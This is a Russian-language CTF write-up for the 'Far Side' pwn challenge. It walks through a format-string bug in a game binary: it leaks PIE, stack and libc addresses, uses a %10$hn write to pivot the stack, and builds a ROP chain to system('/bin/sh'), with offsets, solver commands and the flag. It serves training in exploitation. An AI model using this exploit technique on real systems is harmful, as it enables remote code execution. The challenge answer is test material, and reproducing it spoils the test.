# Far Side — райтап

**Флаг:** `OlympPSUTI{b3_c4r3ful_w1th_f0rm4t_str1ngs!1}`

## Что за задача

PWN-задание про «лунные базы». На вход даётся ELF-бинарник `farside` и Dockerfile с `pwn.red/jail`. В удалённом сервисе флаг лежит в `/flag`, поэтому одной утечки мало — нужен шелл (RCE).

Бинарник собран с отладочной информацией, поэтому структуры и имена функций видны почти как в исходнике. Уязвимость — классическая **format string**: пользовательская «телеметрия» попадает в `printf` как строка формата.

## 1. Разведка

```bash
file files/farside
# ELF 64-bit LSB pie executable, x86-64, dynamically linked,
# with debug_info, not stripped
```

Защиты:

```bash
readelf -lW files/farside | grep -E 'GNU_STACK|GNU_RELRO'
readelf -dW files/farside | grep FLAGS
readelf -sW files/farside | grep stack_chk
```

Итог:

| Защита | Значение |
|---|---|
| PIE | включён |
| Full RELRO | да (`BIND_NOW`) |
| NX | да |
| Stack canary | **нет** |
| Fortify | нет |

Отладочная информация позволяет посмотреть типы:

```bash
gdb -q files/farside -batch \
  -ex 'ptype Moonbase' \
  -ex 'ptype GameState' \
  -ex 'info functions' | head -80
```

Структуры из DWARF (упрощённо):

```c
enum Module {
    MODULE_NONE = 0, MODULE_COMM = 1, MODULE_HABITAT = 2,
    MODULE_SCANNER = 3, MODULE_DRIVE = 4
};

typedef struct {
    char          name[8];           // +0
    char          sample[8];         // +8
    unsigned long sample_data[4];    // +16
    unsigned char comm;              // +48
    unsigned char habitat;           // +49
    unsigned char scanner;           // +50
    unsigned char drive;             // +51
    unsigned char drive_bonus;       // +52
    int           crew_count;        // +56
    unsigned char drive_data[1024];  // +60
    size_t        drive_length;      // +1088
} Moonbase;                          // sizeof = 1096 = 0x448

typedef struct {
    int           score;             // +0
    unsigned int  launches;          // +4
    unsigned int  base_count;        // +8
    unsigned char probe_complete;    // +12
    Moonbase      bases[10];         // +16
} GameState;                         // game @ 0x5060, bases @ 0x5070
```

Dockerfile:

```dockerfile
FROM pwn.red/jail
COPY --from=ubuntu@sha256:84e77dee... / /srv
COPY flag.txt /srv/flag
WORKDIR /srv/app
COPY farside /srv/app/run
ENV JAIL_TIME=60
```

`pwn.red/jail` монтирует `/srv` как корень, значит внутри джейла:

- бинарник — `/app/run`;
- флаг — `/flag`;
- лимит сессии — 60 секунд (`JAIL_TIME=60`).

Базовая libc — Ubuntu 24.04, `GLIBC 2.39-0ubuntu8.7` (важно для оффсетов).

## 2. Логика игры

До ракет нужно один раз запустить зонд (`menu 1`). После этого появляется меню ракет:

- `1` — запустить ракету;
- `2` — показать базы;
- `3` — выход.

У ракеты выбираются два модуля. Нам нужны `comm` (`1`) и `drive` (`4`): `comm` разрешает отчёт по базе, `drive` создаёт уязвимый буфер телеметрии.

При выборе `drive` программа спрашивает длину и читает ровно N сырых байт:

```c
int read_payload(unsigned char *buffer, size_t capacity,
                 size_t *length, char *label)
{
    unsigned int n = read_number(label, 0, (int)capacity);  // capacity = 0x400
    printf("Send %d raw bytes now: ", n);
    int ok = read_exact(buffer, n);                         // сырые байты
    if (ok) { *length = n; printf("\n"); }
    return ok;
}
```

Переполнения здесь нет: `drive_data` — 1024 байта, читается не больше `0x400`. Зато можно передать **произвольные байты**, включая `%` и `\0`.

## 3. Уязвимость

```c
char *build_drive_report(Moonbase *base)
{
    char *report = malloc(0x500);
    sprintf(report, "Shielded drive retransmission packet\n");
    if (base->habitat)
        sprintf(report + strlen(report),
                "Drive manifest: protecting a crew of %d.\n", base->crew_count);
    sprintf(report + strlen(report),
            "Retransmitted telemetry: %.*s\n",
            (unsigned)base->drive_length, base->drive_data);
    return report;
}

void detailed_report(unsigned base_index)
{
    ...
    if (game.bases[base_index].drive != 0) {
        char *report = build_drive_report(&game.bases[base_index]);
        ...
        printf(report);   // <-- наша строка стала форматом
        free(report);
    }
}
```

`printf(report)` — это format string bug. Мы управляем строкой формата целиком (до 1024 байт).

## 4. Расклад аргументов `printf`

Позиции `%1..%5` берутся из регистров `rsi, rdx, rcx, r8, r9`, а `%6+` — со стека вызывающего:

```
argN = rsp + (N - 6) * 8
```

В момент `printf(report)` в `detailed_report` полезны:

| Аргумент | Значение | Смысл |
|---|---|---|
| `%9$p` | `&game.bases[k]` = PIE + `0x5070` | утечка PIE (опционально) |
| `%10$hn` | `main_rbp - 0x20` | **цель записи**: слот сохранённого `rbp` функции `show_bases` |
| `%14$p` | `main_rbp` | база кадра `main` |
| `%19$p` | `libc + 0x2a1ca` | возврат в `__libc_start_call_main`, утечка libc |

Проверяется дампом стека в gdb:

```bash
gdb -q files/farside
(gdb) break *detailed_report+0x13a   # вызов printf(report)
(gdb) run
# ... дойти до отчёта базы с comm+drive ...
(gdb) info registers rbp rsp
(gdb) x/20gx $rsp
```

Позиции `%9/%10/%14/%19` — stack-аргументы, они заданы кадрами самого бинарника и не меняются от запуска к запуску. ASLR меняет значения, но не номера. Регистровые `%1..%5` — «мусор» от предыдущих вызовов, на них как на указатели лучше не опираться.

## 5. Эксплуатация

Нужны **две ракеты в одном соединении**: ASLR внутри одного процесса один.

### Шаг 1. Зонд

`menu 1` — карта поверхности, после этого доступны ракеты.

### Шаг 2. Утечки (база 1)

Ставим базе модули `comm + drive` и отправляем телеметрию:

```
LEAK:%9$p,%14$p,%19$p,END
```

Запрашиваем подробный отчёт (`menu 2` → номер базы). В отчёте появятся три адреса, например:

```
LEAK:0x55ac79cba070,0x7fffabc5b630,0x76823432a1ca,END
```

Считаем:

```python
pie      = arg9  - 0x5070
main_rbp = arg14
libc     = arg19 - 0x2a1ca
```

Проверка корректности: `pie` и `libc` должны быть выровнены по странице (младшие 12 бит нулевые). Если нет — не та libc или не тот оффсет.

### Шаг 3. Запись pivot (база 2)

Прямо переписать адрес возврата нечем: указателя ровно на слот возврата среди аргументов нет. Зато `%10$hn` указывает на сохранённый `rbp` функции `show_bases` (`main_rbp - 0x20`).

Логика pivot:

```
show_bases:  leave -> rbp = [main_rbp - 0x20]   (мы пишем туда 2 младших байта)
             ret   -> возврат в main
main:        ... выход ...
             leave -> rsp = rbp
                      pop rbp
             ret   -> RIP = [pivot + 8]  == наша ROP-цепочка
```

Куда класть ROP? В стековый буфер `pending.drive_data` прошлого вызова `launch_rocket`. Он не затирается до выхода из `main` и вычисляется из кадра:

```
pending.drive_data = launch_rocket_rbp - 0x480 + 0x3C
                   = (main_rbp - 0x20) - 0x480 + 0x3C
                   = main_rbp - 0x464
```

Смещение цепочки внутри буфера выбираем `K = 0x8c`:

```python
drive_data = main_rbp - 0x464
chain      = drive_data + K
pivot      = chain - 8          # leave сначала делает pop rbp
```

`K = 0x8c` нужно для выравнивания: `drive_data % 16 == 0xC`, а `system` падает на `movaps`, если `rsp` не выровнен. `0x8c % 16 == 0xC`, поэтому на входе в `system` получается правильное `rsp % 16 == 8`.

Строка формата для записи:

```python
PREFIX = len(b"Shielded drive retransmission packet\n") \
       + len(b"Retransmitted telemetry: ")            # 62

target16 = pivot & 0xffff
width = (target16 - PREFIX) & 0xffff or 0x10000
fmt = b"%1$" + str(width).encode() + b"c%10$hn"
```

`%1$<width>c` печатает нужное число символов, после чего `%10$hn` записывает младшие 2 байта `pivot` в слот сохранённого `rbp`.

Payload:

```python
payload  = (fmt + b"\x00").ljust(K, b"\x90")
payload += b"".join(p64(x) for x in (
    libc + POP_RDI,   # pop rdi ; ret
    libc + BINSH,     # "/bin/sh"
    libc + RET,       # ret для выравнивания
    libc + SYSTEM,    # system
))
```

Нулевой байт после `fmt` нужен, чтобы `%.*s` и `printf` остановились на конце формата, а не читали ROP-байты как продолжение строки.

### Шаг 4. Выход и ROP

После отчёта по второй базе выходим из меню (`menu 3`):

```
main: leave
      mov rsp, rbp   -> rsp = pivot
      pop rbp        -> rbp = мусор, rsp = pivot + 8
      ret            -> RIP = [pivot + 8] = chain[0]
```

Дальше:

```
chain[0] = pop rdi ; ret
chain[1] = &"/bin/sh"
chain[2] = ret
chain[3] = system
```

`pop rdi` кладёт указатель на `/bin/sh` в первый аргумент, `ret` выравнивает стек, `system("/bin/sh")` даёт шелл. В удалённом джейле читаем `cat /flag`.

## 6. Оффсеты libc

Ubuntu GLIBC 2.39-0ubuntu8.7:

| Символ/гаджет | Оффсет |
|---|---|
| `system` | `0x58750` |
| `"/bin/sh"` | `0x1cb42f` |
| `pop rdi ; ret` | `0x10f78b` |
| `ret` | `0x2882f` |
| `__libc_start_call_main + 0x2a1ca` | `0x2a1ca` |

Как пересчитать под другую libc:

```python
from pwn import *
libc = ELF('./libc.so.6', checksec=False)
print(hex(libc.symbols['system']))
print(hex(next(libc.search(b'/bin/sh'))))
rop = ROP(libc)
print(hex(rop.find_gadget(['pop rdi', 'ret']).address))
print(hex(rop.find_gadget(['ret']).address))
```

У `solve.py` есть режим `--libc /path/to/libc.so.6`: он сам достаёт `system`, `/bin/sh` и `pop rdi; ret` (а `ret` берёт как байт `c3` сразу за гаджетом). Оффсет возврата в libc при необходимости задаётся через `--mainret`.

## 7. Готовый решатель

```bash
cd challenges/cyberolymp-02-far-side

# локально в docker с точной libc (по умолчанию)
python3 solve.py

# локальный бинарник на libc хоста (если она совпадает с целевой)
python3 solve.py --target local

# удалённый сервис
python3 solve.py --target remote --host 136.234.71.172 --port 1337

# пересчитать оффсеты под свою libc
python3 solve.py --libc /path/to/libc.so.6
```

`solve.py` не требует pwntools: у него свой мини-«tube» для процесса, docker-контейнера и TCP-сокета.

## 8. Подводные камни

| Симптом | Причина / что делать |
|---|---|
| `%p` печатается как текст | не те модули: нужны `comm + drive` на одной базе, отчёт через `menu 2 → 1` |
| `libc base` не выровнен по странице | неверный оффсет `0x2a1ca` или не та libc |
| SIGSEGV сразу после `leave` | неверный `pivot` (`main_rbp - 0x464 + K - 8`) или перезаписан ROP |
| SIGSEGV в `system` (`movaps`) | выравнивание: нужно `K % 16 == 0xC` (здесь `0x8c`) |
| `width == 0` | используйте `0x10000` вместо нуля (`%65536c`) |
| Шелл есть, флага нет | в удалённом джейле `cat /flag`; локально в docker — `/app/flag.txt` |
| Не успели | `JAIL_TIME=60` секунд на сессию |
| Docker build не идёт | нужен интернет для `pwn.red/jail` и `ubuntu@sha256:84e77dee...` |

## 9. Локальная проверка

Точная libc есть в образе из Dockerfile. Быстрый запуск без сборки jail:

```bash
docker run --rm -i -v "$PWD/files:/app:ro" \
  ubuntu@sha256:84e77dee7d1bc93fb029a45e3c6cb9d8aa4831ccfcc7103d36e876938d28895b \
  /app/farside
```

Полная сборка:

```bash
docker build -t farside-local files/
docker run --rm -i farside-local
```

Проверка эксплойта:

```bash
python3 solve.py --target docker
```

Ожидаемый результат (адреса каждый раз разные):

```
[+] &game.bases[0] = 0x556e8211a070  -> PIE       = 0x556e82115000
[+] main_rbp       = 0x7fff16cf9bf0
[+] libc ret       = 0x7f08719a71ca  -> libc base = 0x7f087197d000
[+] chain=0x7fff16cf9818 pivot=0x7fff16cf9810 target16=0x9810 width=38866 payload_len=172
...
Mission control signing off.
OlympPSUTI{b3_c4r3ful_w1th_f0rm4t_str1ngs!1}
__PWNED__
[+] ФЛАГ: OlympPSUTI{b3_c4r3ful_w1th_f0rm4t_str1ngs!1}
```
